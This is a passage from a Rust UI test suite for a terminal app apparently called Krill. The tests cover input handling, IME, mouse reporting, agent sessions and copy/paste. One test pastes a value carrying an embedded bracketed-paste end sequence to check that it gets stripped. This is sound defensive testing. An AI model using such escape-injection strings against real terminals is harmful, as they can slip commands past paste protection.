        sessions: vec![session(1), session(2)],
        trees: std::collections::BTreeMap::new(),
    };
    let fetched = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let set = |cx: &mut VisualTestContext, link: Link| {
        cx.update(|_, cx| view.update(cx, |s, cx| s.set_link(link, cx)));
        cx.run_until_parked();
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.set_link(Link::Up, cx);
            s.sidebar.update(cx, |b, cx| {
                b.connect_source(Arc::new(Memory(snapshot, fetched.clone())), cx);
            });
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("reconnected-banner").is_none());

    set(cx, Link::Down);
    assert!(
        cx.debug_bounds("link-banner").is_none(),
        "automatic reconnect stays in the background"
    );
    set(cx, Link::Up);
    assert!(cx.debug_bounds("reconnected-banner").is_none());

    cx.executor().advance_clock(Duration::from_secs(2));
    cx.run_until_parked();
    assert!(cx.debug_bounds("link-banner").is_none());
    assert!(cx.debug_bounds("reconnected-banner").is_none());
    assert!(fetched.load(std::sync::atomic::Ordering::SeqCst) >= 2);
}

/// 오래 비운 뒤 돌아와도 요약 팝업을 띄우지 않고 마지막 생존 시각만 갱신한다.
#[gpui::test]
fn absence_tracking_stays_quiet(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("quiet-away"));
    view.update(cx, |s, cx| {
        s.layout.set_last_seen_unix_ns(1);
        s.start_away_tracking(cx);
    });
    cx.executor().advance_clock(away::HEARTBEAT);
    cx.run_until_parked();
    assert!(view.read_with(cx, |s, _| s.layout.last_seen_unix_ns().unwrap() > 1));
    assert!(cx.debug_bounds("away-summary").is_none());
    assert!(cx.debug_bounds("notice").is_none());
}

/// 빈 작업 공간: 브랜드 타일·세션 생존 문구가 단축키 행 위에 보인다.
#[gpui::test]
fn empty_workspace_shows_brand_and_survival_line(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("empty-brand"));
    cx.run_until_parked();
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert!(layout_of(&view, cx).tabs().is_empty());
    let tile = cx.debug_bounds("empty-brand-tile").expect("brand tile");
    let tagline = cx.debug_bounds("empty-tagline").expect("tagline");
    let row = cx.debug_bounds("empty-new-terminal").expect("shortcut row");
    assert_eq!(tile.size.width, px(48.));
    assert!(tile.bottom() <= tagline.top() && tagline.bottom() <= row.top());
    assert!(cx.debug_bounds("titlebar-brand-mark").is_some());
}

/// OWE-490: 특수 키·IME 확정 텍스트가 포커스 칸 세션의 INPUT으로 가고, 화면 프레임의 제목이 탭 이름이 된다.
#[gpui::test]
fn keys_ime_and_frames_reach_the_focused_pane(cx: &mut TestAppContext) {
    use std::io::Read as _;
    use std::os::unix::net::UnixStream;

    use krill_proto::input::Input;
    use krill_proto::screen::{Msg as _, Op, Revision, Seq, encode_update};

    let (view, cx) = open(cx, state_path("pane-io"));
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(std::time::Duration::from_secs(2)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(3), ours, cx);
        });
    });
    cx.run_until_parked();

    // Cmd+Backspace는 단축키로 삼키지 않고 Ctrl+U(줄 시작까지 지움)로 보낸다.
    cx.simulate_keystrokes("enter ctrl-c cmd-backspace");
    // 조합 중 글자는 보내지 않고, 확정 텍스트만 보낸다.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.replace_and_mark_text_in_range(None, "ㅎ", None, window, cx);
            // W1: IME가 조합 중 글자를 다시 읽으면 preedit를 돌려준다(nil이면 자모마다 새 조합).
            let mut adjusted = None;
            assert_eq!(
                s.text_for_range(0..5, &mut adjusted, window, cx).as_deref(),
                Some("ㅎ")
            );
            assert_eq!(adjusted, Some(0..1));
        });
    });
    cx.simulate_input("한");

    let mut got = Vec::new();
    let mut last = None;
    while got.len() < 4 {
        let (k, b) = krill_proto::ipc::read_frame(&mut theirs).unwrap().unwrap();
        let input = Input::decode(k, &b).unwrap();
        last = Some(input.id);
        got.push(input.bytes);
    }
    assert_eq!(
        got,
        [
            b"\r".to_vec(),
            vec![3],
            vec![0x15],
            "한".as_bytes().to_vec()
        ]
    );
    theirs.set_nonblocking(true).unwrap();
    assert!(theirs.read(&mut [0; 16]).is_err(), "no more input");
    // 숨긴 칸은 ACK를 기다리는 입력이 없을 때만 연결을 놓는다.
    let ack = krill_proto::input::InputAck {
        id: last.unwrap(),
        result: krill_proto::input::InputResult::Applied,
    }
    .encode()
    .unwrap();
    let (k, b) = krill_proto::ipc::read_frame(&mut ack.as_slice())
        .unwrap()
        .unwrap();
    cx.update(|_, cx| view.update(cx, |s, cx| assert!(s.on_frame(pane, k, &b, cx))));
    // 단축키는 세션에 가지 않고, 새 탭으로 안 보이게 된 칸은 연결을 닫는다(EOF).
    cx.simulate_keystrokes("cmd-t");
    assert_eq!(theirs.read(&mut [0; 16]).unwrap(), 0);

    // 숨긴 칸은 앱에 남는 것이 없다(MK-035). 다시 돌아와 화면 프레임을 넣는다.
    assert!(cx.update(|_, cx| view.read(cx).live.is_empty()));
    cx.simulate_keystrokes("cmd-shift-[");
    let (ours, _theirs) = UnixStream::pair().unwrap();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(3), ours, cx);
            let ops = vec![Op::Reset { cols: 4, lines: 1 }, Op::Title("빌드".into())];
            let frame = &encode_update(Revision(1), Seq(1), ops).unwrap()[0];
            let (k, b) = krill_proto::ipc::read_frame(&mut &frame[..])
                .unwrap()
                .unwrap();
            assert!(s.on_frame(pane, k, &b, cx));
        });
    });
    cx.run_until_parked();
    assert_eq!(
        cx.update(|_, cx| view.read(cx).titles.get(&pane).cloned()),
        Some("빌드".to_owned())
    );
}

/// MK-029: 협상된 키·IME 확정·SGR 마우스가 실제 입력 장부를 거치고 Cmd+클릭은 URL을 연다.
#[gpui::test]
fn tui_modes_keys_ime_mouse_and_cmd_link(cx: &mut TestAppContext) {
    use krill_proto::input::Input;
    use krill_proto::screen::{Link as ScreenLink, Msg as _, Op, Revision, Seq, encode_update};
    use krill_proto::term_modes::{Modes, TERM_MODES};

    let (view, cx) = open(cx, state_path("tui-input"));
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(Duration::from_secs(2)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(3), ours, cx);
            let modes = Modes {
                kitty: 7,
                flags: Modes::MOUSE_CLICK | Modes::SGR_MOUSE,
            };
            let body = postcard::to_stdvec(&modes).unwrap();
            assert!(s.on_frame(pane, TERM_MODES, &body, cx));
            let ops = vec![
                Op::Reset { cols: 20, lines: 4 },
                Op::Links {
                    line: 0,
                    links: vec![ScreenLink {
                        column: 0,
                        cols: 3,
                        uri: "https://example.com/문서".into(),
                    }],
                },
            ];
            let frame = &encode_update(Revision(1), Seq(0), ops).unwrap()[0];
            let (k, body) = ipc::read_frame(&mut &frame[..]).unwrap().unwrap();
            assert!(s.on_frame(pane, k, &body, cx));
        });
    });
    cx.run_until_parked();
    let mut input = || {
        let (k, body) = ipc::read_frame(&mut theirs).unwrap().unwrap();
        Input::decode(k, &body).unwrap().bytes
    };
    cx.simulate_keystrokes("shift-enter enter ctrl-c");
    assert_eq!(input(), b"\x1b[13;2u");
    assert_eq!(input(), b"\r");
    assert_eq!(input(), b"\x03");
    // 한글 조합은 전송하지 않고 확정할 때 report-all + associated-text 형식으로 보낸다.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            let modes = Modes {
                kitty: 24,
                flags: Modes::MOUSE_CLICK | Modes::SGR_MOUSE,
            };
            assert!(s.on_frame(pane, TERM_MODES, &postcard::to_stdvec(&modes).unwrap(), cx));
            s.replace_and_mark_text_in_range(None, "ㅎ", None, window, cx);
        });
    });
    cx.simulate_input("한");
    assert_eq!(input(), b"\x1b[54620;1;54620u");
    let (bounds, cell) = cx.update(|_, cx| view.read(cx).live[&pane].painted.get());
    let at = point(
        bounds.origin.x + cell.width / 2.,
        bounds.origin.y + cell.height / 2.,
    );
    cx.simulate_mouse_down(at, MouseButton::Left, Modifiers::default());
    assert_eq!(input(), b"\x1b[<0;1;1M");
    cx.simulate_mouse_up(at, MouseButton::Left, Modifiers::default());
    assert_eq!(input(), b"\x1b[<0;1;1m");
    let cmd = Modifiers {
        platform: true,
        ..Modifiers::default()
    };
    cx.simulate_mouse_down(at, MouseButton::Left, cmd);
    cx.simulate_mouse_up(at, MouseButton::Left, cmd);
    // macOS NSURL 호환을 위해 비ASCII 경로는 percent-encoding 해서 연다.
    assert_eq!(
        cx.opened_url().as_deref(),
        Some("https://example.com/%EB%AC%B8%EC%84%9C")
    );
    // 우클릭은 프로그램으로, ⇧+우클릭은 Krill 메뉴 몫이라 보내지 않는다.
    cx.simulate_mouse_down(at, MouseButton::Right, Modifiers::default());
    assert_eq!(input(), b"\x1b[<2;1;1M");
    cx.simulate_mouse_up(at, MouseButton::Right, Modifiers::default());
    assert_eq!(input(), b"\x1b[<2;1;1m");
    cx.simulate_mouse_down(at, MouseButton::Right, Modifiers::shift());
    cx.simulate_mouse_up(at, MouseButton::Right, Modifiers::shift());
    theirs.set_nonblocking(true).unwrap();
    let mut extra = [0; 1];
    assert!(
        std::io::Read::read(&mut theirs, &mut extra).is_err(),
        "Cmd+click, Shift+right-click and preedit send no input"
    );
}

/// OWE-488: 프로필 버튼은 새 칸에 해당 id를 전달한다. YOLO 세션에도 배지는 없다.
#[gpui::test]
fn agent_button_opens_profile_and_yolo_has_no_badge(cx: &mut TestAppContext) {
    use krill_proto::control::AgentProfile;

    let (view, cx) = open(cx, state_path("agents"));
    let pane = layout_of(&view, cx).active_tab().focused;
    let (ours, _theirs) = UnixStream::pair().unwrap();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(8), ours, cx);
            s.live.get_mut(&pane).unwrap().launch = Some(AgentLaunch {
                profile: "fixture".into(),
                permission: Permission::Yolo,
            });
            s.agents = Some(AgentSettings {
                permission: Permission::Manual,
                profiles: vec![AgentProfile {
                    id: "fixture".into(),
                    name: "Fixture".into(),
                }],
            });
            s.link = Link::Up;
            cx.notify();
        });
    });
    cx.run_until_parked();
    // 기본 권한이 YOLO라 탭·패인 헤더에 YOLO 배지를 띄우지 않는다.
    assert!(
        cx.debug_bounds("yolo-badge").is_none(),
        "YOLO session shows no badge"
    );
    // OWE-576: 새 세션 메뉴의 첫 프로필 단축키(⌥⌘1). 목록 밖 단축키는 아무것도 하지 않는다.
    cx.simulate_keystrokes("alt-cmd-2");
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);
    cx.simulate_keystrokes("alt-cmd-1");
    cx.run_until_parked();
    cx.update(|_, cx| {
        let s = view.read(cx);
        assert_eq!(s.layout.tabs().len(), 2);
        assert_eq!(
            s.launch_for(s.layout.active_tab().focused).program,
            pane::Program::Agent {
                id: "fixture".into()
            }
        );
    });
}

/// MK-055: 폴더 선택은 기존 세션을 보존하고 새 탭을 만든다.
#[gpui::test]
fn folder_tab_and_agent_use_selected_directory(cx: &mut TestAppContext) {
    let path = state_path("folder");
    let (view, cx) = open(cx, path.clone());
    let folder = PathBuf::from("/tmp/한글 'folder'");
    view.update(cx, |this, cx| {
        let old = this.layout.active_tab().focused;
        this.layout.set_session(old, krill_proto::SessionId(420));
        Shell::choose_folder(cx);
    });
    assert!(cx.did_prompt_for_paths());
    cx.simulate_path_prompt_response(|options| {
        assert!(options.directories);
        assert!(!options.files);
        assert!(!options.multiple);
        Some(vec![folder.clone()])
    });
    cx.run_until_parked();
    view.update(cx, |this, cx| {
        let old = this.layout.tabs()[0].focused;
        assert_eq!(this.folder(), folder);
        assert_eq!(this.layout.session(old), Some(krill_proto::SessionId(420)));
        this.new_folder_tab_on(
            this.launch_host.clone(),
            &this.folder(),
            Program::Agent { id: "codex".into() },
            cx,
        );
        let launch = this.launch_for(this.layout.active_tab().focused);
        assert_eq!(launch.program, Program::Agent { id: "codex".into() });
        assert_eq!(launch.cwd, folder.as_os_str().as_bytes());
        assert_eq!(this.layout.tabs().len(), 3);
    });
    let before_cancel = layout_of(&view, cx);
    view.update(cx, |_, cx| Shell::choose_folder(cx));
    cx.simulate_path_prompt_response(|_| None);
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx), before_cancel);
    let restored = cx.update(|_, cx| cx.new(|cx| Shell::new(Some(path.clone()), cx)));
    cx.run_until_parked();
    restored.update(cx, |this, _| {
        assert_eq!(this.folder(), folder);
        assert_eq!(
            this.launch_for(this.layout.active_tab().focused).program,
            Program::Agent { id: "codex".into() }
        );
    });
}

/// 전역 토글의 성공·실패는 인메모리 IPC로 확인한다(외부 IO 없음).
#[gpui::test]
fn agent_permission_changes_only_after_successful_reply(cx: &mut TestAppContext) {
    use krill_app_core::pane::AgentClient;
    use std::sync::Mutex;

    #[derive(Debug)]
    struct MemoryAgents(Mutex<(Permission, bool)>);
    impl AgentClient for MemoryAgents {
        fn settings(
            &self,
            _: &Paths,
            permission: Option<Permission>,
        ) -> std::io::Result<AgentSettings> {
            let mut state = self
                .0
                .lock()
                .map_err(|_| std::io::Error::other("fixture poisoned"))?;
            if state.1 {
                return Err(std::io::Error::other("fixture save failed"));
            }
            if let Some(permission) = permission {
                state.0 = permission;
            }
            Ok(AgentSettings {
                permission: state.0,
                profiles: Vec::new(),
            })
        }
    }
    let memory = Arc::new(MemoryAgents(Mutex::new((Permission::Manual, false))));
    let (view, cx) = open(cx, state_path("agent-toggle"));
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.agent_client = memory.clone();
            s.paths = Some(Paths {
                socket: PathBuf::new(),
                holder: PathBuf::new(),
                krilld: PathBuf::new(),
            });
            s.link = Link::Up;
            s.agents = Some(AgentSettings {
                permission: Permission::Manual,
                profiles: Vec::new(),
            });
            cx.notify();
        });
    });
    cx.run_until_parked();
    // 새 세션 메뉴의 YOLO 항목이 부르는 것과 같은 경로.
    let choose = |cx: &mut VisualTestContext, permission| {
        view.update(cx, |s, cx| s.load_agents(Some(permission), cx));
        cx.run_until_parked();
    };
    assert!(cx.debug_bounds("new-session").is_some());
    assert!(cx.debug_bounds("yolo-global").is_none());
    choose(cx, Permission::Yolo);
    assert_eq!(memory.0.lock().unwrap().0, Permission::Yolo);
    assert!(
        cx.debug_bounds("yolo-global").is_some(),
        "global YOLO is visible"
    );
    cx.update(|_, cx| {
        assert_eq!(
            view.read(cx).agents.as_ref().unwrap().permission,
            Permission::Yolo
        );
    });
    memory.0.lock().unwrap().1 = true;
    choose(cx, Permission::Manual);
    cx.update(|_, cx| {
        let s = view.read(cx);
        assert_eq!(s.agents.as_ref().unwrap().permission, Permission::Yolo);
        assert_eq!(
            s.notice.as_deref(),
            Some(krill_app_core::i18n::catalog::settings::IO_GENERIC.get())
        );
        assert!(!s.agents_busy);
    });
}

/// OWE-492: 칸을 닫아도 세션은 남고(레이아웃에서만 빠짐), 분리된 세션을 누르면 새 탭에 다시 붙는다.
#[gpui::test]
fn detached_session_reopens_in_new_tab(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("detached"));
    let s = krill_proto::SessionId(7);
    cx.update(|_, cx| {
        view.update(cx, |t, cx| {
            let p = t.layout.active_tab().focused;
            t.layout.set_session(p, s);
            t.change(true, cx, Layout::close_pane);
        });
    });
    assert!(layout_of(&view, cx).tabs().is_empty());
    assert!(layout_of(&view, cx).sessions().is_empty());

    cx.update(|_, cx| {
        let d = view.read(cx).detached.clone();
        d.update(cx, |_, cx| cx.emit(detached::Open(s)));
    });
    cx.run_until_parked();
    let l = layout_of(&view, cx);
    assert_eq!(l.tabs().len(), 1);
    assert_eq!(l.session(l.active_tab().focused), Some(s));
}

/// OWE-506: 세션을 만든 뒤 붙기만 실패하면 그 세션을 레이아웃에 적는다. 안 적으면 다시 시도할 때 `want`가 비어 세션을
/// 또 만든다.
#[gpui::test]
fn hiding_first_attach_keeps_creation_until_session_is_recorded(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("hidden-first-attach"));
    view.update(cx, |s, cx| {
        let pane = s.layout.active_tab().focused;
        let live = Live::new(Task::ready(()));
        let creation = Arc::clone(&live.creation);
        assert!(close::Creation::publish(&creation, SessionId(108)));
        s.live.insert(pane, live);
        s.creations.insert(pane, Arc::clone(&creation));
        s.layout.new_tab();
        s.sync(cx);
        assert!(
            s.live.contains_key(&pane),
            "hiding must not cancel the pending Create/Attach continuation"
        );
        s.layout.activate(0);
        s.sync(cx);
        assert!(
            Arc::ptr_eq(&s.live[&pane].creation, &creation),
            "showing must reuse the same pending creation"
        );
        s.layout.activate(1);
        let next = s.settled(
            pane,
            Ok(Got::Live {
                session: SessionId(108),
                linked: Err(std::io::Error::new(
                    std::io::ErrorKind::TimedOut,
                    "attach delayed",
                )),
                prior_cold: None,
            }),
            cx,
        );
        assert!(matches!(next, Next::Gone));
        assert_eq!(s.layout.session(pane), Some(SessionId(108)));
        assert!(
            !s.live.contains_key(&pane),
            "settled hidden panes must release their screen connection"
        );
    });
}

#[gpui::test]
fn attach_failure_after_create_keeps_session(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("attach-fail"));
    let s = krill_proto::SessionId(9);
    let pane = layout_of(&view, cx).active_tab().focused;
    let next = cx.update(|_, cx| {
        view.update(cx, |t, cx| {
            t.live.insert(pane, Live::new(Task::ready(())));
            let err = std::io::Error::new(std::io::ErrorKind::TimedOut, "attach timed out");
            t.settled(
                pane,
                Ok(Got::Live {
                    session: s,
                    linked: Err(err),
                    prior_cold: None,
                }),
                cx,
            )
        })
    });
    assert!(matches!(next, Next::Retry));
    assert_eq!(layout_of(&view, cx).session(pane), Some(s));
    cx.update(|_, cx| {
        let l = &view.read(cx).live[&pane];
        assert_eq!(l.error.as_deref(), Some("attach timed out"));
    });
}

/// MK-057: Cmd+J 팔레트가 사이드바 스냅샷으로 세션을 찾고, Enter로 새 탭에 열고 닫힌다. Esc·Cmd+J 다시 누르기도 닫는다.
#[gpui::test]
fn jump_palette_opens_session(cx: &mut TestAppContext) {
    use krill_proto::SessionId;
    use krill_proto::control::{AgentState, AgentStatus};
    use std::sync::Arc;

    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }
    let session = |id, state, tree: &str| sidebar::Session {
        id: SessionId(id),
        status: AgentStatus {
            state,
            agent: "claude".into(),
            ..AgentStatus::UNKNOWN
        },
        worktree: Some(tree.into()),
        cwd: None,
        account: None,
    };
    let snapshot = sidebar::Snapshot {
        sessions: vec![
            session(5, AgentState::Working, "/repo/main"),
            session(9, AgentState::Waiting, "/repo/feature"),
        ],
        trees: [(
            "/repo".into(),
            vec!["/repo/main".into(), "/repo/feature".into()],
        )]
        .into(),
    };
    let (view, cx) = open(cx, state_path("jump"));
    cx.update(|_, cx| {
        let sidebar = view.read(cx).sidebar.clone();
        sidebar.update(cx, |s, cx| s.connect_source(Arc::new(Memory(snapshot)), cx));
    });
    cx.run_until_parked();
    let is_open = |cx: &mut VisualTestContext| cx.update(|_, cx| view.read(cx).jump.is_some());

    cx.simulate_keystrokes("cmd-j");
    assert!(is_open(cx));
    cx.simulate_keystrokes("cmd-j");
    assert!(!is_open(cx));
    cx.simulate_keystrokes("cmd-j");
    cx.simulate_keystrokes("escape");
    assert!(!is_open(cx));

    cx.simulate_keystrokes("cmd-j");
    // 현재 언어의 입력 대기 상태로 거르면 세션 9 하나.
    cx.simulate_input(krill_app_core::i18n::catalog::sidebar::STATE_1.get());
    cx.simulate_keystrokes("enter");
    assert!(!is_open(cx));
    let l = layout_of(&view, cx);
    assert_eq!(l.tabs().len(), 2);
    assert_eq!(l.session(l.active_tab().focused), Some(SessionId(9)));
    // 포커스가 셸로 돌아와 단축키가 다시 듣는다.
    assert!(cx.update(|window, cx| view.read(cx).focus.is_focused(window)));
}

/// OWE-851: 상태바 팝오버(리소스·히스토리)는 Esc로 닫힌다(PTY로 `\x1b`가 새지 않게 먼저 삼킨다).
#[gpui::test]
fn status_popovers_close_on_escape(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("esc-popovers"));
    cx.run_until_parked();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.resources
                .update(cx, krill_app_core::resources::Panel::toggle);
            s.history
                .update(cx, krill_app_core::agent_history::Panel::toggle);
        });
    });
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).resources.read(cx).is_open()));
    assert!(cx.update(|_, cx| view.read(cx).history.read(cx).is_open()));
    cx.update(|window, cx| {
        let focus = view.read(cx).focus.clone();
        window.focus(&focus, cx);
    });
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(!cx.update(|_, cx| view.read(cx).resources.read(cx).is_open()));
    assert!(!cx.update(|_, cx| view.read(cx).history.read(cx).is_open()));
}

/// OWE-768: AI Vault 팝오버를 먼저 열지 않아도 `Cmd+J`가 볼트 스캔·검색을 연동하고
/// 방향키와 Enter로 볼트 항목을 선택해 새 탭에서 재개한다.
#[gpui::test]
fn jump_palette_loads_vault_without_opening_popover_and_resumes_by_keyboard(
    cx: &mut TestAppContext,
) {
    use krill_proto::SessionId;
    use krill_proto::agent_history::{
        Action, Agent, Entry, Response, SearchSnapshot, Snapshot, VaultAgent, VaultHit, VaultTarget,
    };
    use krill_proto::control::{Reply, Request};
    use std::sync::{Arc, Mutex};

    let resumed = Arc::new(Mutex::new(Vec::new()));
    let resumed_seen = resumed.clone();
    let call: krill_app_core::agent_history::Call = Arc::new(move |r| {
        Ok(Reply::AgentHistory(match r {
            Request::AgentHistory(Action::Scan) => Response::Scanned(Snapshot {
                entries: vec![Entry {
                    agent: Agent::Claude,
                    id: "11111111-2222-4333-8444-555555555555".into(),
                    cwd: "/tmp/vault-a".into(),
                    modified: 10,
                }],
                truncated: false,
                skipped: false,
            }),
            Request::AgentHistory(Action::Search(_)) => Response::Searched(SearchSnapshot {
                hits: vec![
                    VaultHit {
                        agent: VaultAgent::Claude,
                        id: "11111111-2222-4333-8444-555555555555".into(),
                        cwd: "/tmp/vault-a".into(),
                        modified: 20,
                        title: "Vault First".into(),
                        summary: String::new(),
                        snippet: "oauth token".into(),
                        role: "assistant".into(),
                        score: 100,
                    },
                    VaultHit {
                        agent: VaultAgent::Codex,
                        id: "22222222-2222-4333-8444-555555555555".into(),
                        cwd: "/tmp/vault-b".into(),
                        modified: 15,
                        title: "Vault Second".into(),
                        summary: String::new(),
                        snippet: "oauth refresh".into(),
                        role: "assistant".into(),
                        score: 90,
                    },
                ],
                truncated: false,
                skipped: false,
            }),
            Request::AgentHistory(Action::ResumeVault(target)) => {
                resumed_seen.lock().unwrap().push(target.clone());
                Response::Resumed {
                    session: SessionId(88),
                }
            }
            _ => unreachable!(),
        }))
    });

    let (view, cx) = open(cx, state_path("jump-vault"));
    cx.update(|_, cx| {
        let history = view.read(cx).history.clone();
        history.update(cx, |h, _| h.set_call(call));
        assert!(!history.read(cx).is_open());
    });

    cx.simulate_keystrokes("cmd-j");
    cx.run_until_parked();
    // 팝오버를 열지 않았어도 Cmd+J 오픈 시 초기 스캔 결과가 들어온다.
    assert_eq!(
        cx.update(|_, cx| {
            view.read(cx)
                .jump
                .as_ref()
                .unwrap()
                .0
                .read(cx)
                .vault_matches()
                .count()
        }),
        1
    );

    // 검색어 입력 시 전문 검색 결과(2건)가 연동되고, 방향키(down)와 Enter로 2번째 볼트 항목을 재개한다.
    cx.simulate_input("oauth");
    cx.run_until_parked();
    assert_eq!(
        cx.update(|_, cx| {
            view.read(cx)
                .jump
                .as_ref()
                .unwrap()
                .0
                .read(cx)
                .vault_matches()
                .count()
        }),
        2
    );

    cx.simulate_keystrokes("down enter");
    cx.run_until_parked();

    assert_eq!(
        resumed.lock().unwrap().as_slice(),
        &[VaultTarget {
            agent: VaultAgent::Codex,
            id: "22222222-2222-4333-8444-555555555555".into(),
            cwd: "/tmp/vault-b".into(),
            modified: 15,
        }]
    );
    let l = layout_of(&view, cx);
    assert_eq!(l.tabs().len(), 2);
    assert_eq!(l.session(l.active_tab().focused), Some(SessionId(88)));
}

/// CLI에서 만든 세션을 사이드바로 열어도 해당 워크트리·일반 폴더가 Open in의 대상이다.
#[gpui::test]
fn sidebar_selection_sets_folder_for_open_in_and_new_agent(cx: &mut TestAppContext) {
    struct Memory;
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(sidebar::Snapshot {
                sessions: vec![
                    sidebar::Session {
                        id: krill_proto::SessionId(7),
                        status: krill_proto::control::AgentStatus::UNKNOWN,
                        worktree: Some("/repo/tree".into()),
                        cwd: Some("/repo/tree/src".into()),
                        account: None,
                    },
                    sidebar::Session {
                        id: krill_proto::SessionId(8),
                        status: krill_proto::control::AgentStatus::UNKNOWN,
                        worktree: None,
                        cwd: Some("/tmp/일반 폴더".into()),
                        account: None,
                    },
                ],
                ..sidebar::Snapshot::default()
            })
        }
    }
    let (view, cx) = open(cx, state_path("sidebar-folder"));
    view.update(cx, |this, cx| {
        this.sidebar.update(cx, |s, cx| {
            s.connect_source(std::sync::Arc::new(Memory), cx);
        });
    });
    cx.run_until_parked();
    for (id, folder) in [(7, "/repo/tree"), (8, "/tmp/일반 폴더")] {
        view.update(cx, |this, cx| {
            this.sidebar.update(cx, |_, cx| {
                cx.emit(sidebar::Selected(krill_proto::SessionId(id)));
            });
        });
        cx.run_until_parked();
        view.update(cx, |this, cx| {
            assert_eq!(this.folder(), PathBuf::from(folder));
            assert_eq!(
                this.layout.session(this.layout.active_tab().focused),
                Some(krill_proto::SessionId(id))
            );
            this.new_folder_tab_on(
                this.launch_host.clone(),
                &this.folder(),
                Program::Agent { id: "codex".into() },
                cx,
            );
            assert_eq!(this.folder(), PathBuf::from(folder));
        });
    }
}

/// MK-078: 스크린 리더가 새 세션 버튼들을 "에이전트 새 세션" 그룹으로 읽는다.
#[gpui::test]
fn new_session_buttons_are_a_named_group(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("a11y-agents"));
    let (role, label) = cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            let group = s.render_agents(window, cx);
            let mut node = gpui::accesskit::Node::new(gpui::Role::Unknown);
            gpui::Element::write_a11y_info(&group, &mut node);
            (
                gpui::Element::a11y_role(&group),
                node.label().map(str::to_owned),
            )
        })
    });
    assert_eq!(role, Some(gpui::Role::Group));
    assert_eq!(label.as_deref(), Some(text::AGENTS.get()));
}

/// MK-033: 끌어 선택 → Cmd+C, Cmd+V(bracketed), 파일 드롭(셸 이스케이프), OSC 52 쓰기 → 시스템 클립보드.
#[gpui::test]
fn select_copy_paste_drop_and_osc52(cx: &mut TestAppContext) {
    use krill_proto::clipboard::Clipboard;
    use krill_proto::input::Input;
    use krill_proto::screen::{Cell, Msg as _, Op, Revision, Seq, encode_update};
    use krill_proto::term_modes::{Modes, TERM_MODES};

    let (view, cx) = open(cx, state_path("select"));
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(Duration::from_secs(2)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    let frame = |s: &mut Shell, f: &[u8], cx: &mut Context<Shell>| {
        let (k, b) = ipc::read_frame(&mut &f[..]).unwrap().unwrap();
        assert!(s.on_frame(pane, k, &b, cx));
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(3), ours, cx);
            let modes = Modes {
                kitty: 0,
                flags: Modes::BRACKETED_PASTE,
            };
            let body = postcard::to_stdvec(&modes).unwrap();
            assert!(s.on_frame(pane, TERM_MODES, &body, cx));
            let row = |t: &str| {
                t.chars()
                    .map(|ch| Cell {
                        ch,
                        ..Cell::default()
                    })
                    .collect()
            };
            let ops = vec![
                Op::Reset { cols: 20, lines: 2 },
                Op::Line {
                    line: 0,
                    cells: row("hello world"),
                },
                Op::Line {
                    line: 1,
                    cells: row("둘째"),
                },
            ];
            frame(s, &encode_update(Revision(1), Seq(0), ops).unwrap()[0], cx);
        });
    });
    cx.run_until_parked();
    let (bounds, cell) = cx.update(|_, cx| view.read(cx).live[&pane].painted.get());
    let at = |col: f32, line: f32| {
        point(
            bounds.origin.x + cell.width * (col + 0.5),
            bounds.origin.y + cell.height * (line + 0.5),
        )
    };
    // "world"를 거꾸로 끌어 선택한다.
    drag(cx, at(10., 0.), at(6., 0.));
    cx.simulate_keystrokes("cmd-c");
    let clip = |cx: &mut VisualTestContext| cx.read_from_clipboard().and_then(|c| c.text());
    assert_eq!(clip(cx).as_deref(), Some("world"));
    // 움직이지 않은 클릭은 선택을 지운다.
    drag(cx, at(1., 1.), at(1., 1.));
    assert!(cx.update(|_, cx| view.read(cx).live[&pane].selection.is_none()));

    let mut input = || {
        let (k, body) = ipc::read_frame(&mut theirs).unwrap().unwrap();
        Input::decode(k, &body).unwrap().bytes
    };
    cx.write_to_clipboard(ClipboardItem::new_string("ls\n\x1b[201~x".to_owned()));
    cx.simulate_keystrokes("cmd-v");
    assert_eq!(input(), b"\x1b[200~ls\n[201~x\x1b[201~");

    // OWE-507: ⌘V 직후에도 파일 드롭이 마우스 모달리티로 전환되어 칸의 `on_drop`에 도달한다.
    assert!(cx.update(|window, _| window.last_input_was_keyboard()));
    let paths = ExternalPaths(
        [PathBuf::from("/tmp/a b"), PathBuf::from("/tmp/it's")]
            .into_iter()
            .collect(),
    );
